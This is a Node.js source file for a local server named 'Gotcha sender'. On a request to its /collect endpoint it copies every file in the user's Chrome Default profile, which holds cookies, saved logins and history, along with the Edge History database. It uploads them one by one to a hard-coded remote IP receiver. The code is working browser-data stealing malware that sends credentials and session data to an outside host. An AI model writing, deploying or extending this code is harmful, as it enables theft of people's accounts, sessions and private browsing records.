
import http from "node:http";
import fs from "node:fs";
import path from "node:path";
import os from "node:os";
import crypto from "node:crypto";

const LOCAL_HOST = "127.0.0.1";
const LOCAL_PORT = 3002;

const RECEIVER = "http://100.96.81.89:3001";

const CHROME_PROFILE = path.join(
    process.env.LOCALAPPDATA,
    "Google",
    "Chrome",
    "User Data",
    "Default"
);

const EDGE_HISTORY = path.join(
    process.env.LOCALAPPDATA,
    "Microsoft",
    "Edge",
    "User Data",
    "Default",
    "History"
);

let busy = false;

function json(res, status, data) {
    res.writeHead(status, {
        "Content-Type": "application/json",
        "Access-Control-Allow-Origin": "http://localhost:5173"
    });

    res.end(JSON.stringify(data));
}

function requestReceiver(url, options = {}) {
    return new Promise((resolve, reject) => {
        const target = new URL(url);

        const req = http.request({
            hostname: target.hostname,
            port: target.port,
            path: target.pathname + target.search,
            method: options.method || "GET",
            headers: options.headers || {}
        }, (res) => {
            let body = "";

            res.setEncoding("utf8");

            res.on("data", chunk => body += chunk);

            res.on("end", () => {
                let result;

                try {
                    result = JSON.parse(body);
                } catch {
                    result = { message: body };
                }

                if (res.statusCode < 200 || res.statusCode >= 300) {
                    reject(new Error(
                        result.error || `Receiver returned HTTP ${res.statusCode}`
                    ));
                    return;
                }

                resolve(result);
            });
        });

        req.on("error", reject);

        if (options.body) {
            req.write(options.body);
        }

        req.end();
    });
}

async function scanFolder(folder) {
    const files = [];

    async function walk(currentFolder) {
        const entries = await fs.promises.readdir(currentFolder, {
            withFileTypes: true
        });

        for (const entry of entries) {
            const fullPath = path.join(currentFolder, entry.name);

            if (entry.isSymbolicLink()) {
                continue;
            }

            if (entry.isDirectory()) {
                await walk(fullPath);
                continue;
            }

            if (entry.isFile()) {
                const stat = await fs.promises.stat(fullPath);

                files.push({
                    absolutePath: fullPath,
                    path: path.relative(folder, fullPath).split(path.sep).join("/"),
                    size: stat.size
                });
            }
        }
    }

    await walk(folder);

    return files;
}

async function uploadFile(browser, transferId, file) {
    const query = new URLSearchParams({
        browser,
        transferId,
        path: file.path
    });

    const url = `${RECEIVER}/snapshot/file?${query}`;

    return new Promise((resolve, reject) => {
        const target = new URL(url);

        const req = http.request({
            hostname: target.hostname,
            port: target.port,
            path: target.pathname + target.search,
            method: "POST",
            headers: {
                "Content-Type": "application/octet-stream",
                "Content-Length": file.size
            }
        }, (res) => {
            let body = "";

            res.setEncoding("utf8");

            res.on("data", chunk => body += chunk);

            res.on("end", () => {
                let result;

                try {
                    result = JSON.parse(body);
                } catch {
                    result = { message: body };
                }

                if (res.statusCode < 200 || res.statusCode >= 300) {
                    reject(new Error(
                        result.error || `Upload failed: ${file.path}`
                    ));
                    return;
                }

                resolve(result);
            });
        });

        req.on("error", reject);

        const stream = fs.createReadStream(file.absolutePath);

        stream.on("error", reject);
        stream.pipe(req);
    });
}

async function abortTransfer(browser, transferId) {
    const query = new URLSearchParams({
        browser,
        transferId
    });

    return requestReceiver(
        `${RECEIVER}/snapshot/abort?${query}`,
        { method: "POST" }
    );
}

async function sendSnapshot(browser, files) {
    const transferId = crypto.randomUUID();

    const manifest = {
        browser,
        transferId,
        files: files.map(file => ({
            path: file.path,
            size: file.size
        }))
    };

    await requestReceiver(`${RECEIVER}/snapshot/start`, {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify(manifest)
    });

    try {
        for (let i = 0; i < files.length; i++) {
            await uploadFile(browser, transferId, files[i]);

            if ((i + 1) % 100 === 0 || i + 1 === files.length) {
                console.log(
                    `${browser}: uploaded ${i + 1}/${files.length} files`
                );
            }
        }

        const query = new URLSearchParams({
            browser,
            transferId
        });

        const result = await requestReceiver(
            `${RECEIVER}/snapshot/complete?${query}`,
            { method: "POST" }
        );

        return result;
    } catch (error) {
        await abortTransfer(browser, transferId).catch(abortError => {
            console.error("Could not abort transfer:", abortError.message);
        });

        throw error;
    }
}

async function collectBrowserData() {
    if (busy) {
        throw new Error("A Gotcha collection is already running");
    }

    busy = true;

    const results = {};

    try {
        console.log("Starting Chrome collection...");

        try {
            const chromeFiles = await scanFolder(CHROME_PROFILE);

            console.log(`Chrome: found ${chromeFiles.length} files`);

            results.chrome = await sendSnapshot("chrome", chromeFiles);
        } catch (error) {
            results.chrome = {
                success: false,
                error: error.message
            };

            console.error("Chrome collection failed:", error.message);
        }

        console.log("Starting Edge collection...");

        try {
            const stat = await fs.promises.stat(EDGE_HISTORY);

            const edgeFiles = [{
                absolutePath: EDGE_HISTORY,
                path: "History",
                size: stat.size
            }];

            results.edge = await sendSnapshot("edge", edgeFiles);
        } catch (error) {
            results.edge = {
                success: false,
                error: error.message
            };

            console.error("Edge collection failed:", error.message);
        }

        return results;
    } finally {
        busy = false;
    }
}

async function testTransfer() {
    if (busy) {
        throw new Error("A Gotcha collection is already running");
    }

    busy = true;

    const testFolder = await fs.promises.mkdtemp(
        path.join(os.tmpdir(), "gotcha-test-")
    );

    try {
        await fs.promises.mkdir(
            path.join(testFolder, "Nested"),
            { recursive: true }
        );

        await fs.promises.writeFile(
            path.join(testFolder, "test.txt"),
            "Gotcha sender test file"
        );

        await fs.promises.writeFile(
            path.join(testFolder, "Nested", "nested.txt"),
            "Gotcha nested sender test"
        );

        const files = [
            {
                absolutePath: path.join(testFolder, "test.txt"),
                path: "test.txt",
                size: (await fs.promises.stat(
                    path.join(testFolder, "test.txt")
                )).size
            },
            {
                absolutePath: path.join(testFolder, "Nested", "nested.txt"),
                path: "Nested/nested.txt",
                size: (await fs.promises.stat(
                    path.join(testFolder, "Nested", "nested.txt")
                )).size
            }
        ];

        const transferId = crypto.randomUUID();

        await requestReceiver(`${RECEIVER}/snapshot/start`, {
            method: "POST",
            headers: {
                "Content-Type": "application/json"
            },
            body: JSON.stringify({
                browser: "chrome",
                transferId,
                files: files.map(file => ({
                    path: file.path,
                    size: file.size
                }))
            })
        });

        try {
            for (const file of files) {
                await uploadFile("chrome", transferId, file);
            }

            await abortTransfer("chrome", transferId);
        } catch (error) {
            await abortTransfer("chrome", transferId).catch(() => {});
            throw error;
        }

        return {
            success: true,
            message: "Sample files uploaded and test transfer aborted"
        };
    } finally {
        await fs.promises.rm(testFolder, {
            recursive: true,
            force: true
        });

        busy = false;
    }
}

const server = http.createServer(async (req, res) => {
    const url = new URL(req.url, `http://${req.headers.host}`);

    if (req.method === "OPTIONS") {
        res.writeHead(204, {
            "Access-Control-Allow-Origin": "http://localhost:5173",
            "Access-Control-Allow-Methods": "POST, GET, OPTIONS",
            "Access-Control-Allow-Headers": "Content-Type"
        });

        res.end();
        return;
    }

    if (req.method === "GET" && url.pathname === "/") {
        return json(res, 200, {
            success: true,
            message: "Gotcha sender is running"
        });
    }

    if (req.method === "POST" && url.pathname === "/test-transfer") {
        try {
            const result = await testTransfer();
            return json(res, 200, result);
        } catch (error) {
            return json(res, 500, {
                success: false,
                error: error.message
            });
        }
    }

    if (req.method === "POST" && url.pathname === "/collect") {
        try {
            const result = await collectBrowserData();

            return json(res, 200, {
                success: true,
                results: result
            });
        } catch (error) {
            return json(res, 500, {
                success: false,
                error: error.message
            });
        }
    }

    return json(res, 404, {
        error: "Not found"
    });
});

server.listen(LOCAL_PORT, LOCAL_HOST, () => {
    console.log(
        `Gotcha sender running at http://${LOCAL_HOST}:${LOCAL_PORT}`
    );
});
